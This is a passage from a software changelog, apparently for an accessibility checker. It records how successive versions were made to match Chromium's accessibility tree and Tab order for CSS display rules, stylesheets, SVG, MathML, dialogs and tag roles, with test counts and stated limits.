  `aria-hidden` holding something reachable, scroll regions) run once per width in
  `SHEET_WIDTHS`; a finding only one width has ends with "(at 390 px wide)" or "(at 1280 px wide)".

**Checked against Chromium:** new `tests/make_sheet_display_chromium.py` reuses the Tab-stop
recorder's pieces: 371 pages (71 by hand, 300 from a fixed seed) at two sizes, 2,454 element
answers, 856 Tab stops, plus every site page at both sizes from a local web server with scripts
off (each stop written as `tag:k`, with a hash of the page and its stylesheet so a later page edit
skips that replay instead of failing it), in about 40 seconds; twice gave the same file byte for
byte (`tests/sheet_display_chromium.json`). The checker matches Chromium on **all 2,454** element
answers, the Tab order of every page at both sizes, and **all 24** site page-and-width Tab orders.
Without the pass (what 0.5.328 did): **246** answers wrong on **190** page-and-size runs. Two fresh
runs of 600 pages each at both sizes (other seeds, not kept): **0 of 3,934** and **0 of 3,966**
wrong. Three misses the first record run found were fixed before it was kept: `revert-layer` in
`style` over a sheet, a comment inside `display`, and a quoted attribute value with a space.

**Proof:** `tests/test_a11y_sheet_display.py`, 181 tests: the record is whole, from Chromium 159,
uses nothing the checker skips, and its two widths differ on at least 20 pages; all 71 hand pages
one by one at both widths; the generated pages; every element answer; 246 wrong without sheets;
every site page at both widths (skipped, not failed, if the page changed since) and 18 of 24 wrong
without sheets; the Menu button only on a phone; the cascade order case by case; with no sheets
`declared_display` and `_box_display` give `aria_check`'s answers on every element of this record
and 0.5.328's; media queries read and not read; selectors not read and never at rest; specificity;
skipped rules counted; the comment gap; a page with a skip link hidden on a phone gets one finding
marked "(at 390 px wide)". Deliberate breaks, each caught by the record: **9 of 9** (no
`!important`, no specificity, every `@media` true, the old `revert-layer`, `>` read as a space,
pseudo-classes ignored, `hidden` read past the sheets, `:hover` read as matching, comments dropped).

**The real site** gives the same answer: `a11y_check` 12 pass, 17 notes, 0 failures, the same
findings (none is width-only), and `python -m app.aria_check` prints exactly what it printed before.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. A rule
is skipped (the element keeps what it had, and `apply_sheets` counts it) when it uses `+`, `~`,
`:not()`, `:is()`, `:has()`, `:nth-*()`, `:checked`, `:disabled`, attribute operators (`~=`, `^=`,
...), `@supports`, `@layer`, `@container`, `@import` or a media feature not listed above. `:focus`
rules are read as not matching: Tab itself changes what they match, and that isn't modelled. A
selector list keeps the parts this checker reads even if another part is invalid CSS (a browser
drops the whole rule). `revert-layer !important` in `style` wasn't recorded. `aria_check` still
reads the `style` attribute only. `visibility` is still not read (read since 0.5.330, below).

### What `display` takes out of the Tab order (0.5.328, `display-v1`)

Tested in software, and every answer checked against the Tab key in Chromium 159; no screen reader.
Closes the limit 0.5.327 wrote down: "`display:none` in `style` still doesn't take anything out of
the Tab order, HTML or SVG".

- **Asked the real thing first.** Probes in Chromium 159 (84 pages, kept as the hand part of the
  record) pinned the rules before any code changed:
  - `display: none` in the `style` attribute takes the element and everything inside it out, in
    HTML, SVG and MathML; a `display: block` further in brings nothing back. The last valid
    `display` wins and `!important` beats the rest (the reading `aria-v24` already had);
  - a closed `<dialog>` and a `<datalist>` hold no Tab stops (the browser's own stylesheet gives
    them `display: none`) unless `style` gives them another `display`; `hidden` with
    `style="display:block"` or `display: revert` is reachable again, `revert-layer` keeps it hidden;
  - `hidden="until-found"` keeps the element itself (a `tabindex` on it works) and hides what it
    holds only on a box that can hide it: not on a `<span>` or `style="display:inline"`, but yes
    when a flex or grid parent turns that inline box into a block (CSS calls it "blockifying";
    the old `-webkit-box` doesn't). A `<details>` with no `<summary>` loses its built-in stop the
    same way;
  - `display: contents` takes the element itself out, not what it holds; on replaced elements
    (`<input>`, `<select>`, `<textarea>`, `<iframe>`, `<video>`, `<img>`, ...), on MathML and on
    SVG elements other than `<g>`, `<use>`, `<tspan>` and a nested `<svg>` it works like `none`. A
    `<details>` with `display: contents` has no `tabindex` at all (not first with `1`, not taken
    out with `-1`);
  - SVG elements also read their own `display` attribute (`display="none"`, any letter case,
    spaces around it ignored; `style` beats it); HTML and MathML ignore a `display` attribute;
  - an `<area>` follows its image: its own `display` and its `<map>`'s don't count;
  - a checked radio that isn't drawn leaves its group as if nothing were checked.
- **Found (0.5.327)**, with the real 0.5.327 checker against the new record: **510 of 1,635**
  elements on **261 of 384** pages were read wrong.
- **Fixed** (`app/a11y_check.py`, `display-v1`, standard library only): `computed_display` (what
  an element's `display` computes to, reusing `aria_check`'s reader for the `style` attribute and
  the browser's stylesheet; `_sheet_none` reads `hidden` by this parser's own namespaces), `display_none`, `hides_contents` (with blockifying), `_no_box` and
  `_tabindex`, used by `_out_of_page`, `tab_stop` and the order. `aria_check`'s box rule for
  `until-found` was split out as `display_hides_contents` so both share it; `aria-v24`'s answers
  are unchanged.

**Checked against Chromium:** new `tests/make_display_tab_stops_chromium.py` reuses the Tab-stop
recorder with pages of its own: 384 (84 by hand, 300 from a fixed seed), 1,635 elements, 395 Tab
stops, in about 25 seconds; twice gave the same file byte for byte
(`tests/display_tab_stops_chromium.json`). The checker matches Chromium on **all 1,635** elements
and the Tab order of every page. Three runs of 600 new pages each (other seeds, not kept): **0 of
2,606**, **0 of 2,619** and **0 of 2,597** Tab answers wrong once the rules the first two runs found
were recorded and fixed (13 misses before: the flex parent, the `<details>` cases).

**Proof:** `tests/test_a11y_display_tab_stops.py`, 113 tests: the record is whole, from Chromium
159, and its pages are the generator's pages; no page depends on what isn't modelled; the parser
builds Chromium's page; the checker matches Chromium on every page, element and Shift+Tab order;
all 84 hand pages one by one; with `display-v1` switched off (a fixture), 510 elements on 261
pages come back wrong, the same count as the real 0.5.327 file; each rule above on its own; the
split-out box rule gives `aria_check` its old answer on every element; every site page's Tab order
is the same with the pass on and off. One existing test was changed: with `foreign-v1` switched off,
`test_a11y_foreign_tab_stops.py` now counts 408 wrong on 248 pages (409 on 249 before), because
`<svg hidden="until-found">` read as HTML is an inline box that hides nothing. Deliberate breaks of the fix: **17 of 18 caught**; the 16th
(not checking that SVG's `display` attribute is a valid value) changes nothing observable, since an
invalid value is neither `none` nor `contents`. One break (SVG's `display: inherit` read as
`inline`) got through at first, so two more hand pages were recorded in Chromium and a test added.

**The real site** gives the same answer: `a11y_check` 12 pass, 17 notes, 0 failures, same findings,
and `python -m app.aria_check` prints exactly what it printed before on all 11 pages.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. Only
the `style` attribute and SVG's `display` attribute are read, not stylesheets (a `.hidden { display:
none }` class still leaves a link a Tab stop here). Written down, not modelled: `visibility: hidden`
takes an element out of the Tab order and `visibility: visible` inside it brings it back; a `<use>`
pointing at a focusable element adds a Tab stop for the copy inside it (recorded as the `<use>`);
`ruby`, `math` and `-webkit-inline-box` boxes aren't blockified; a `<details>` with both
`display: contents` and `hidden="until-found"` wasn't recorded. `aria_check` doesn't blockify an
`until-found` box inside a flex or grid parent either (its `aria-v24` record has none).

### SVG drawn inside a page is read the way Chromium reads it (0.5.326, `aria-v25`)

Tested in software, and every answer checked against Chromium's own accessibility tree; no screen
reader. Closes the last of the three limits 0.5.324 wrote down: "an `<svg role="none"
tabindex="-1">` becomes an `image` in Chromium and no role here".

- **Asked the real thing first.** Probes in Chromium 159 (about 125 pages, kept as the
  hand-written part of the record) pinned the rules before any code changed:
  - an `<svg>` in the page is an `image` when it holds any element (even an empty `<g>`, a
    `<title>`, a `<style>`), or has a name, focus, a global attribute or an `aria-hidden` that isn't
    `true`; an empty one is left out;
  - as soon as something inside it is kept (text in a `<text>`, a link, anything named, focusable,
    holding a `<title>` or given a role, content in a `<foreignObject>`), Chromium calls it
    `SvgRoot` instead, a word of its own that isn't an ARIA role;
  - `role="none"` on it is undone by `tabindex` and by the global attributes (even empty), not by
    `focusable="true"`, `contenteditable` or `aria-hidden="false"`;
  - inside it, a `<g>`, another `<svg>`, an `<a>` without `href` or a `<foreignObject>` is a
    `group`, a shape (`<circle>`, `<rect>`, `<path>`, ...) a `graphics-symbol`, a `<use>` a
    `graphics-object` and an `<image>` an `image`, but only when it is named (even `aria-label="
    "`, or an `aria-labelledby` that names nothing), focusable, holds a `<title>` (even empty),
    or has a global attribute or an `aria-hidden` that isn't `true`; otherwise it is left out;
  - the `hidden` attribute and `hidden="until-found"` do nothing on any SVG element (they belong
    to HTML; a `<div hidden="until-found" style="display:block">` does hide what it holds), and
    neither does `contenteditable`; `display:none` in `style` and `aria-hidden="true"` hide as
    usual;
  - a `<symbol>` and what it holds are left out (it is only drawn through a `<use>`), and so is a
    `<foreignObject>` inside a `<defs>`; other things in a `<defs>` stay.
- **Found (0.5.325)**, with the real checker against the new record: **127 of 513** recorded
  elements were read wrong. Every `<svg>` without a role was read as no role, so
  `<svg role="none" tabindex="-1">`, which Chromium announces as an image, got no message; every
  shape, group and `<use>` was read as no role; `<svg hidden>` (shown by Chromium) was read as
  hidden; and what a `<symbol>` holds was read as shown.
- **Fixed** (`app/aria_check.py`, `aria-v25`, standard library only): `in_svg` (an `<svg>` or
  inside one, with no `<foreignObject>` in between), `svg_root`, `_svg_kept`,
  `_svg_something_kept`, `svg_role` and `svg_not_drawn`. `chromium_role` asks `svg_role` where an
  SVG tag decides the role; `hidden`, `until-found` and `contenteditable` are skipped on SVG
  elements; `screen_hidden` leaves out `svg_not_drawn`. axe-core's own reading (`implicit_role`)
  is unchanged.

**Checked against Chromium:** new `tests/make_svg_roles_chromium.py` builds pages holding one
`<svg>` (sometimes inside a link, a button, a paragraph, a `hidden` or an editable `<div>`) with a
role word and zero to three attributes, holding zero to three parts (`<g>`, nested `<svg>`,
shapes, `<use>`, `<image>`, `<text>`, `<a>`, `<defs>`, `<symbol>`, `<foreignObject>` with HTML in
it), each with its own role word, attributes, sometimes a `<title>` and sometimes a part inside:
425 pages (125 by hand, 300 from a fixed seed), 938 elements with Chromium's role, name and parent,
in about 3 seconds; twice gave the same file byte for byte (`tests/svg_roles_chromium.json`). The
checker now matches Chromium on **all 513** compared elements. Two runs of 600 new pages each
(other seeds, not kept) matched on **616 of 621** and **589 of 591**; the 7 misses are the three
patterns written down below.

**Proof:** `tests/test_aria_svg_roles.py`, 98 tests: the record is whole, from Chromium 159, and
its pages are the generator's pages; the parser builds Chromium's page; 30 of Chromium's own
answers on the hand pages; the record holds enough of each answer; the checker matches Chromium on
every element; 0.5.325's reading gets exactly 127 wrong (the same 127 the real 0.5.325 file gets
wrong); 8 elements SVG or not; 36 outermost `<svg>` readings; 29 readings inside one; 14 elements
hidden or not; `contenteditable` never makes an SVG element focusable (it still does inside a
`<foreignObject>`); `<svg role="none" tabindex="-1">` now gets a message naming `img`, a nested
`<svg>` one naming `group` and a shape one naming `graphics-symbol`; no message where `role="none"`
holds; the real site gets nothing new and `--help` names `aria-v25`. One existing test was
changed, honestly: `test_aria_tag_roles.py` leaves the new record out of "records made for other
rules" (its recorder imports that file's page reader), so its numbers stay 1,462 and 1,284.
Deliberate breaks of the fix: **16 of 16 caught** (the `hidden`, `until-found` and
`contenteditable` skips, the `svg_role` call, `<foreignObject>` ending SVG, a `<title>` keeping,
`aria-hidden` keeping, `<symbol>` and `<defs>` not drawn, an empty `<svg>` left out, `SvgRoot`,
text content, a `<title>` not undoing `role="none"`, `<a>` as a group, shape roles).

**The real site** gives the same answer: `python -m app.aria_check` prints exactly what it printed
before on all 11 pages (their one inline `<svg>`, on tokenomics.html, says `role="img"` with a
name).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked.
`SvgRoot` is read as no role, like Chromium's other words of its own (`Abbr`, `Legend`, ...), so
`<svg role="none" tabindex="-1"><text>hi</text></svg>` still gets no message though Chromium keeps
it. Written down, not modelled (seen only in the fresh runs): a link inside an editable `<div>`
doesn't take focus in Chromium, so its `role="none"` holds (not SVG-only: the checker counts any
link with `href` as focusable); a `<g>` with `display:none` in `style` stays in Chromium's tree
when it has a role or `aria-hidden="false"`; a focusable `<symbol>` still turns the `<svg>` around
it into `SvgRoot`. Only `<defs>` was tried as the place a `<foreignObject>` isn't drawn
(`<clipPath>`, `<mask>`, `<marker>` and `<pattern>` weren't). The site checker's Tab-order rule
(`a11y_check`) still treats `hidden` on an `<svg>` as hiding what it holds. *(Fixed in 0.5.327,
below.)*

### SVG and MathML are read the way the browser builds them, for the Tab key (0.5.327, `foreign-v1`)

Tested in software, and every answer checked against the Tab key in Chromium 159; no screen reader.
Closes the limit 0.5.326 wrote down: "The site checker's Tab-order rule (`a11y_check`) still treats
`hidden` on an `<svg>` as hiding what it holds".

- **Asked the real thing first.** Probes in Chromium 159 (about 190 pages, kept as the hand part
  of the record) pinned the rules before any code changed:
  - `hidden` and `inert` do nothing on SVG or MathML elements (`<svg hidden><a href>` is a Tab
    stop); on HTML around the `<svg>`, or inside a `<foreignObject>`, they work as usual;
  - inside SVG or MathML, HTML's tag names are that language's tags: `<svg><button>`,
    `<svg><input>` and `<math><a href>` are never Tab stops, and `<svg><input>` isn't empty
    (what follows sits inside it). `<div>`, `<span>`, `<img>`, `<p>` and about 40 more close
    the `<svg>` and land after it. HTML comes back inside `<foreignObject>`, `<title>`, `<desc>`,
    a MathML text tag (`<mi>`, `<mo>`, `<mn>`, `<ms>`, `<mtext>`) and `<annotation-xml
    encoding="text/html">`;
  - an SVG `<a>` is a Tab stop with `href` or `xlink:href` (any value, even empty); `tabindex`
    works on any drawn SVG or MathML element; `contenteditable` on one turns nothing on;
  - SVG draws only what a container (`<svg>`, `<g>`, `<a>`, `<switch>`, `<foreignObject>`) holds;
    a shape (`<rect>`, `<circle>`, `<use>`, `<image>`, ...) takes focus but nothing inside it
    does; `<tspan>`, `<textPath>` and `<a>` count only inside a `<text>`; `<switch>` draws its
    first child; every other SVG tag (`<defs>`, `<symbol>`, `<title>`, `<desc>`, `<clipPath>`,
    `<mask>`, `<pattern>`, `<marker>`, gradients, filters, animations, `<script>`, `<style>`,
    unknown ones like `<svg><template>`) draws neither itself nor what it holds;
  - MathML draws every tag (unknown ones too) but `<mphantom>`, what an `<mspace>` holds and all
    but the first child of `<semantics>`; HTML in MathML is drawn only inside a text tag.
- **Found (0.5.326)**, with the real 0.5.326 checker against the new record: **406 of 2,108**
  elements on **251 of 491** pages were read wrong, and the parser put **125** elements under the
  wrong parent.
- **Fixed** (`app/a11y_check.py`, `foreign-v1`, standard library only): the parser gives every
  element a namespace (`Node.ns`: `html`, `svg` or `math`), follows the standard's integration
  points, closes the `<svg>` for the tags that break out, keeps HTML's empty elements open in
  foreign content, lets `/>` close only SVG and MathML elements, never walks an end tag past an
  integration point, and stops Python 3.13's parser reading `<title>` and `<textarea>` as plain
  text inside SVG or MathML (CI's 3.11 never did). The Tab order reads `hidden`, `inert`,
  `<template>`, `<details>`, `disabled` and the built-in stops only on HTML elements, reads
  `contenteditable` only on HTML elements, and a new `foreign_not_drawn` says what SVG and MathML
  never draw. One older miss fixed on the way: an `<a contenteditable>` with no `href` is a Tab
  stop (an editing box), which `tab-stops-v1` had read as none. `aria_check` is unchanged.

**Checked against Chromium:** new `tests/make_foreign_tab_stops_chromium.py` reuses
`tests/make_tab_stops_chromium.py`'s recorder (one change there: `_run` takes a list of pages)
with pages of its own: an optional HTML wrapper, an `<svg>` or `<math>` with or without `hidden`,
`inert`, `tabindex`, `contenteditable` or `aria-hidden`, zero to two inner wrappers and one to four
targets, SVG, MathML or HTML, put anywhere. 491 pages (191 by hand, 300 from a fixed seed), 2,138
elements, 371 Tab stops, in about 30 seconds; twice gave the same file byte for byte
(`tests/foreign_tab_stops_chromium.json`). The checker now matches Chromium on **all 2,138**
elements, in Tab order and parent, on Python 3.11 and 3.13. Two runs of 600 new pages each (other
seeds, not kept): **0 of 2,867** and **1 of 2,946** Tab answers wrong (0.5.326: 363 and 372), and
6 parents wrong, all one older parser shortcut written down below.

**Proof:** `tests/test_a11y_foreign_tab_stops.py`, 299 tests: the record is whole, from Chromium
159, holds every SVG and MathML tag probed on its own, and its pages are the generator's pages; the
parser builds Chromium's page and finds every element; the checker matches Chromium on every page
and element; all 191 hand pages one by one; with `foreign-v1` switched off (a fixture), 409
elements on 249 pages come back wrong and `<svg hidden>` hides its link again; 20 namespace
readings; the parser's empty elements, `/>`, breakout tags, `<font>`, end tags and `<title>` on
every Python; 19 stops 0.5.326 missed; 32 places Chromium never stops; `<fieldset disabled>` in
MathML; a radio inside SVG; `foreign_not_drawn` for each kind; the `aria-hidden` rule now fails an
SVG link `hidden` doesn't hide and no longer fails four things Chromium never stops on; the
skip-link rule sees the SVG link first; the real site still passes. Deliberate breaks of the fix:
**18 of 18 caught** (the breakout, the empty elements, `/>`, the plain-text override, the end-tag
stop, `hidden` skipped on foreign elements, the not-drawn check, shapes, `<switch>`, `<semantics>`,
`<mphantom>`, `<a>` in `<a>`, `xlink:href`, HTML stops in foreign content, foreign
`contenteditable`, `<a contenteditable>`, MathML text tags, `<textPath>` placement). The one that
got through at first (the end-tag stop) led to two more hand pages recorded in Chromium.

**The real site** gives the same answer: `a11y_check` 12 pass, 17 notes, 0 failures, with the same
findings as before, and `python -m app.aria_check` prints exactly what it printed before on all 11
pages.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. Only
the Tab order and the parser moved: `aria_check` still reads `<svg><title><b>` as SVG (HTML comes
back inside an SVG `<title>`), and still reads `contenteditable` on MathML. Written down, not
modelled (seen in the fresh runs): an `<a>` inside an `<a>` closes the first one in HTML (the
parser nests them; an older shortcut, not SVG-only); a positive `tabindex` on an SVG shape inside
an editable box is kept by Chromium on some pages (shapes only) and dropped on others (with text
in the `<svg>`), and is read as dropped here. `<switch>` is read as drawing its first child; its
`systemLanguage` and `requiredExtensions` tests aren't read. `display:none` in `style` still
doesn't take anything out of the Tab order, HTML or SVG. An SVG or MathML element inside
`<annotation-xml>` or an `<svg>` in a MathML layout tag wasn't recorded.

### What the browser's own stylesheet hides, and options Chromium never focuses (0.5.325, `aria-v24`)

Tested in software, and every answer checked against Chromium's own accessibility tree; no screen
reader. Closes two of the three limits 0.5.324 wrote down: "a closed `<dialog>` is left out of
Chromium's tree while `chromium_role` says `dialog`; an `<option>` or `<optgroup>` with
`role="none" tabindex="-1"` is hidden by Chromium though this checker keeps it". The third (an
`<svg>` with `role="none" tabindex="-1"` is an `image` in Chromium) is still open.

- **Asked the real thing first.** Probes in Chromium 159 (about 250 pages) pinned the rules
  before any code changed:
  - a `<dialog>` without `open`, and a `<datalist>`, are left out with everything inside, like the
    `hidden` attribute, because the browser's own stylesheet gives all three `display: none`;
  - so a `display` in the element's `style` attribute shows any of them again, with any value CSS
    accepts except `none` and `revert-layer`; `revert` shows a `hidden` element but not a closed
    dialog or a datalist (it goes back to exactly the stylesheet rule that hid them). An invalid
    value (`bogus`, `'block'`, `bl/**/ock`, `run-in`) is skipped; the last valid `display` wins and
    `!important` beats the rest; comments and CSS escapes (`bl\ock`) are read as CSS reads them;
  - `hidden="until-found"` (exactly that, any letter case) keeps the element itself and leaves out
    what it holds, but only when it draws a box that can hide its contents (block, inline-block,
    flex, grid, list item, table cell; not an inline `<span>`, `contents`, a table, a table row,
    `ruby` or `math`). A `<dialog>` is positioned absolutely by the browser, so its box is always
    block-level: even `display: inline` hides what it holds;
  - an `<option>` or `<optgroup>` inside a drop-down `<select>` never takes focus, so `tabindex` or
    `contenteditable` doesn't undo its `role="none"`, while `aria-live`, `aria-label` and the other
    global attributes still do. In a list box the same holds only for a disabled option, a
    disabled optgroup or an option inside one (a disabled `<select>` or `<fieldset>` doesn't
    count);
  - a `<select>` is a list box when `multiple` is set or `size`, read with HTML's integer rules, is
    above 1 (`" 2"`, `"+2"` and `"2x"` count).
- **Found (0.5.324)**, with the real checker against the new record: **252 of 1,225** recorded
  elements were read wrong. A closed dialog was called a `dialog` and what it held was kept; a
  `hidden` element that `style` shows again, `hidden="until-found"` itself, and
  `display:none;display:block` were all read as hidden; `<select><option role="none"
  tabindex="-1">` was said to be undone (a message about a problem Chromium doesn't have); and
  `<select size=" 2">` was called a `combobox`.
- **Fixed** (`app/aria_check.py`, `aria-v24`, standard library only): a small reader for the
  `style` attribute's `display` (`inline_display`, `display_value_ok`), `not_drawn` (what gets
  `display: none`, from `style` or the browser's stylesheet), `box_display` and `_hides_contents`
  (for `until-found`), and `_option_unfocusable` and `select_listbox` for the select rules.
  `screen_hidden` and the table layout check (`_laid_out`) both read through `not_drawn`, so they
  agree. axe-core's own reading (`implicit_role`) changes only where it read `size` wrong.

**Checked against Chromium:** new `tests/make_ua_hidden_chromium.py` builds small pages with
"hider" parts (a `<dialog>`, `<datalist>`, `<div>`, `<span>` or named `<section>`, with or without
`open` or `hidden`, with zero to two `display` declarations, valid or not) holding a `<p>` or a
`<button>`, and "select" parts (drop-down or list box selects holding options and optgroups with a
role word and focus, global or do-nothing attributes): 357 pages (57 by hand, 300 from a fixed
seed), 1,761 elements with Chromium's role, name and parent, in about 3 seconds; twice gave the same
file byte for byte (`tests/ua_hidden_chromium.json`). The checker now matches Chromium on **1,223
of the 1,225** compared elements; the other 2 are the hand-recorded pages of a quirk written down
below. A second run of 600 new pages (another seed, not kept) matched on **all 2,480**.

**Proof:** `tests/test_aria_ua_hidden.py`, 99 tests: the record is whole, from Chromium 159, and its
pages are the generator's pages; the parser builds Chromium's page; 26 of Chromium's own answers
on the hand pages; the record holds enough of each answer; the checker matches Chromium everywhere but the
2 written-down pages; 0.5.324's reading gets exactly 252 wrong; 28 `style` readings; 19 elements
hidden or not; 18 `until-found` contents; 10 `size` readings; 12 options focusable or not; no
message on `<select><option role="none" tabindex="-1">`, a message where Chromium still undoes it;
a list whose items sit in a shown `hidden` wrapper isn't called empty, one inside a closed dialog
is; the table layout check reads the same way; the real site gets nothing new and `--help` names
`aria-v24`. One existing test was changed, honestly: `test_aria_tag_roles.py` replays "the six
other records" and now leaves out the new record too (its recorder imports that file's page
reader), so its numbers stay 1,462 and 1,284. Deliberate breaks of the fix: **12 of 12 caught**
(the closed dialog, the datalist, `until-found`, `revert`, `revert-layer`, `!important`, comment
handling, the dialog's block box, inline list items, the drop-down option rule, `size` parsing,
`until-found` contents).

**The real site** gives the same answer: 12 pass, 17 notes, and `python -m app.aria_check` prints
exactly what it printed before on all 11 pages (they have no `<dialog>`, no `<datalist>`, no
`until-found`, and their three `<select>`s hold plain options).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. Only
the `style` attribute is read, not stylesheets, so a class that shows a `hidden` element or hides
a dialog isn't seen (the site checker's own cascade, `a11y_check`, is separate). Written down, not
modelled: an `<optgroup>` in a drop-down `<select role="listbox">` or `role="menu"` is left out by
Chromium, even with `role="group"` (2 hand pages; random selects in the record never get that
role); `<select><option hidden>` stays an option in Chromium though the checker hides it; a
`display` that changes the element's own role (`display: list-item` makes a `<div>` a `listitem`,
`display: table` a table) isn't read; a shown `<datalist>` is `generic` in Chromium while axe-core's
table says `listbox`; tag default boxes come from a list of HTML's block tags (any other tag counts
as inline). The `<svg role="none" tabindex="-1">` limit from 0.5.324 is still open.

### Fourteen more tags are read the way Chromium reads them (0.5.324, `aria-v23`)

Tested in software, and every role checked against Chromium's own accessibility tree; no screen
reader. Closes the limit 0.5.323 wrote down: "Other tags Chromium gives a role that axe-core's
table doesn't (`<blockquote>`, `<code>`, `<strong>`, `<em>`, `<time>`, `<del>`, `<ins>`, `<sub>`,
`<sup>`, `<caption>`, ...) weren't recorded and are still read as no role".

- **Asked the real thing first.** A probe in Chromium 159 (about 80 tags, each plain, with
  `role="none" tabindex="-1"` and with `role="foo"`) found fourteen tags Chromium reads as an ARIA
  role where `chromium_role` said none: `<blockquote>`, `<caption>`, `<code>`, `<mark>`,
  `<strong>` and `<time>` take their own name as their role; `<del>` and `<s>` are a `deletion`,
  `<ins>` an `insertion`, `<em>` an `emphasis`, `<sub>` a `subscript`, `<sup>` a `superscript`,
  and `<hgroup>` and `<address>` a `group`. Other tags got a word only Chromium uses (`Abbr`,
  `DescriptionList`, `Figcaption`, `Legend`, `LabelText`, `Ruby`, `Canvas`, `Video`,
  `PluginObject`, `Iframe`, `MathMLMath`), which isn't an ARIA role; they are left out on purpose.
- **Found (0.5.323)**, with the real checker against the new record: the role of **436 of 647**
  recorded targets was wrong, every one a role Chromium announces read as none. In messages:
  `<strong role="none" tabindex="-1">` or `<sup role="none" aria-live="polite">`, which Chromium
  announces, got no `aria-v21` message, and a label on `<em role="none">` was said to keep
  "this <em>" without naming its role.
- **Fixed** (`app/aria_check.py`, `aria-v23`, standard library only): the fourteen tags are added
  to `_CHROMIUM_TAG_ROLES`, the table `chromium_role` asks when the tag decides (`aria-v22`). No new
  logic: the same `_tag_decides` says when the tag decides (no role word Chromium uses, or a
  `none` undone by focus or an attribute without sticking). axe-core's own reading
  (`implicit_role`, `resolved_role`) is untouched.

**Checked against Chromium:** new `tests/make_more_tag_roles_chromium.py` builds pages the way
0.5.323's recorder does (it imports that recorder's wrappers, role words and attributes) with these
fourteen tags as the targets (a `<caption>` in its own small table): 333 pages (33 by hand, 300 from
a fixed seed), 1,158 elements with Chromium's role, name and parent, in about 2 seconds; twice gave
the same file byte for byte (`tests/more_tag_roles_chromium.json`). The checker now matches Chromium
on **all 647** targets. A second run of 600 new pages (another seed, not kept) matched on **all
1,218**. The other records in `tests/` hold 72 `<em>` (none of the other thirteen tags): all 72
match now, all 72 were wrong before.

**Proof:** `tests/test_aria_more_tag_roles.py`, 44 tests: the record is whole, from Chromium 159,
and its pages are the generator's pages; the parser builds Chromium's page; Chromium's own answers
on the 33 hand pages; the record holds all fourteen tags; the recorder's list and the checker's
table name the same fourteen; roles match Chromium on every target; 0.5.323's reading gets 436
wrong; axe-core's reading of each of the fourteen is unchanged (14 tests); eight hand cases of
`chromium_role`; a message appears on exactly the **67** `role="none"` targets Chromium still
announces, and names Chromium's role every time (0.5.323's reading said nothing there); four
undone cases and a label case by hand; four cases where `none` holds get nothing; the real site
gets nothing new; `--help` names `aria-v23`. One existing test was changed, honestly:
`test_aria_tag_roles.py` replays "the six other records" and now leaves out the new record
(it is built with that file's own recorder, not for another rule), so its numbers stay 1,462 and
1,284. Deliberate breaks of the fix: **10 of 10 caught** (`<s>`, `<time>`, `<caption>` or `<mark>`
dropped; `<hgroup>`, `<address>`, `<em>` or `<blockquote>` given the wrong word; `<sub>`/`<sup>`
swapped; the `_tag_decides` check skipped).

**The real site** gives the same answer: 12 pass, 17 notes (none of the fourteen tags has
`role="none"` or `"presentation"` on any page).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. The
tags Chromium gives only its own word (`Abbr`, `Figcaption`, `Legend`, `LabelText`, ...) are still
read as no role; no message here depends on them, because none is an ARIA role an author could be
told about by name. The probe also showed three things not fixed here: a closed `<dialog>` is left
out of Chromium's tree while `chromium_role` says `dialog`; an `<option>` or `<optgroup>` with
`role="none" tabindex="-1"` is hidden by Chromium though this checker keeps it; and an `<svg>` with
`role="none" tabindex="-1"` becomes an `image` in Chromium while this checker says no role. 0.5.323's
`<p role="doc-abstract">`, 0.5.321's six `<td>` and 0.5.319's radio note are unchanged.

### A `<p>` and a `<form>` are read the way Chromium reads them (0.5.323, `aria-v22`)

Tested in software, and every role checked against Chromium's own accessibility tree; no screen
reader. Closes the gap 0.5.321 wrote down: "`chromium_role` reads a plain `<p>` as no role where
Chromium says `paragraph` (28 elements), a `<form>` with no name as no role where Chromium 159
says `form` (16)", which 0.5.322 met again as its 15 `<p>` misses.

- **Asked the real thing first.** A probe in Chromium 159 (38 pages) pinned the rule before any
  code changed. Wherever the tag decides the role, a `<p>` is a `paragraph` (even an empty one)
  and a `<form>` is a `form`, with or without a name: no role attribute, an empty one, a word
  Chromium passes over (`role="foo"`, or `role="region"`/`"form"` with no name, so
  `<form role="form">` with no name is a `form` though `<div role="form">` is `generic`), an item
  role outside its container (`<p role="listitem">` with no list), or `role="none"` undone by
  focus or an attribute. `role="none"` on its own hides both, and so does a `none` reached by
  passing over an unnamed `form` (`<p role="form none" tabindex="0">`).
- **Found (0.5.322)**, with the real checker against the new record: the role of **373 of 610**
  recorded targets was wrong (203 `<p>` read as no role, 170 `<form>`). In messages: a
  `<p role="none" tabindex="-1">` or `<form role="none" aria-live="polite">` that Chromium shows
  got no `aria-v21` message, and a label on `<p role="none">` was said to keep "this <p>" in the
  tree without naming its role.
- **Fixed** (`app/aria_check.py`, `aria-v22`, standard library only): new `_CHROMIUM_TAG_ROLES`
  (`p` → `paragraph`, `form` → `form`) and `_tag_decides`, which `chromium_role` asks when it finds
  no role. axe-core's own reading (`implicit_role`, `resolved_role`) is left as it was, so the rules
  that port axe-core don't move; only the readers of Chromium's tree do (`aria-v17` to `aria-v21`'s
  messages and `a11y_check`'s list rule, whose answers here compare only with `list` and `listitem`).

**Checked against Chromium:** new `tests/make_tag_roles_chromium.py` writes 320 pages (20 by hand,
300 from a fixed seed), each holding one to three `<p>` or `<form>` targets, sometimes inside a
wrapper (a `role="list"`, a `<ul>`, a list item, a table cell, a `<button>`, a `<label>`, a
`role="none"`, a named `<section>`), with one of 27 role shapes and zero to two attributes (names,
attributes that undo `none`, focus, ones that don't). It records Chromium's role, name and parent
for 1,088 elements in about 2 seconds; twice gave the same file byte for byte
(`tests/tag_roles_chromium.json`). The checker now matches Chromium on **all 610** targets. A second
run of 600 new pages (another seed, not kept) matched on **all 1,217** (0.5.322's reading: 727
wrong). And the six other records in `tests/` that note roles, made for other rules, hold **1,462**
`<p>` and `<form>`: all match now (0.5.322's reading: 1,284 wrong).

**Proof:** `tests/test_aria_tag_roles.py`, 34 tests: the record is whole, from Chromium 159, and its
pages are the generator's pages; the parser builds Chromium's page; Chromium's own answers on the 20
hand pages show the rule; the record holds enough; roles match Chromium on every target; 0.5.322's
reading gets 373 wrong, all of them a paragraph or a form; an unnamed `<form>` is a form; axe-core's
